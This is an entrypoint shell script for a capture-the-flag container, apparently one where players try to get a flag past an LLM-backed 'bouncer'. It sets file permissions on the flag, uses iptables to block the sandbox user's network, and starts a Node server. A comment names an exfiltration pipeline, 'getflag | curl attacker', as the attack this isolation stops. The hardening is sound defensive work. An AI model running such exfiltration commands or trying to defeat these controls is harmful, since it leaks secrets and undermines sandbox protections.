#!/bin/sh
# PID 1, root. Install the flag, lock the sandbox user out of the network, drop
# to the `node` user, serve. One container per team.
#
# The challenge's read primitive is effectively arbitrary command execution as
# the `sandbox` user, so two things must hold no matter what the player runs:
#   1. the flag is reachable only through getflag (perms below), and
#   2. the sandbox user has no outbound network (iptables owner rule below),
#      so `getflag | curl attacker` and any other exfil/SSRF from the tool fail,
#      while the node user keeps the network it needs to reach the Claude API.
set -eu

# production == a real flag was handed in via $FLAG
FLAG_WAS_SET=""
[ -n "${FLAG:-}" ] && FLAG_WAS_SET=1

# --- flag: readable only by flagkeeper, i.e. only via setuid getflag ---------
flag="${FLAG:-}"
if [ -z "$flag" ] && [ -f /opt/flag.fallback ]; then
    flag="$(cat /opt/flag.fallback)"       # local / handout testing
fi
: "${flag:=CYHUB{no_flag_configured}}"
printf '%s\n' "$flag" > /flag.txt
chown flagkeeper:flagkeeper /flag.txt
chmod 400 /flag.txt
unset FLAG flag

# --- notes dir: node writes, sandbox reads -----------------------------------
mkdir -p /tmp/notes
chown node:node /tmp/notes
chmod 755 /tmp/notes

# --- block the sandbox user's outbound traffic -------------------------------
# Needs CAP_NET_ADMIN (docker run --cap-add=NET_ADMIN). If it is missing we warn
# loudly; in production the flag is set, so fail closed there.
if iptables -A OUTPUT -m owner --uid-owner sandbox -j REJECT 2>/dev/null; then
    echo "[entrypoint] sandbox network: blocked"
else
    echo "[entrypoint] WARNING: could not set iptables rule (need --cap-add=NET_ADMIN)." >&2
    if [ -n "${FLAG_WAS_SET:-}" ]; then
        echo "[entrypoint] refusing to start in production without sandbox network isolation." >&2
        exit 1
    fi
    echo "[entrypoint] continuing WITHOUT sandbox network isolation (dev/handout only)." >&2
fi

cd /app
exec setpriv --reuid node --regid node --init-groups \
    env PATH=/usr/local/bin:/usr/bin:/bin NODE_ENV=production PORT=1337 \
        NOTES_DIR=/tmp/notes \
        ANTHROPIC_API_KEY="${ANTHROPIC_API_KEY:-}" \
        DEEPSEEK_API_TOKEN="${DEEPSEEK_API_TOKEN:-}" \
        ANTHROPIC_BASE_URL="${ANTHROPIC_BASE_URL:-}" \
        BOUNCER_MODEL="${BOUNCER_MODEL:-}" \
        BOUNCER_TEMPERATURE="${BOUNCER_TEMPERATURE:-0}" \
        RATE_WINDOW_MS="${RATE_WINDOW_MS:-60000}" \
        RATE_MAX="${RATE_MAX:-15}" \
        VISIT_BUDGET="${VISIT_BUDGET:-0}" \
    node server/index.js
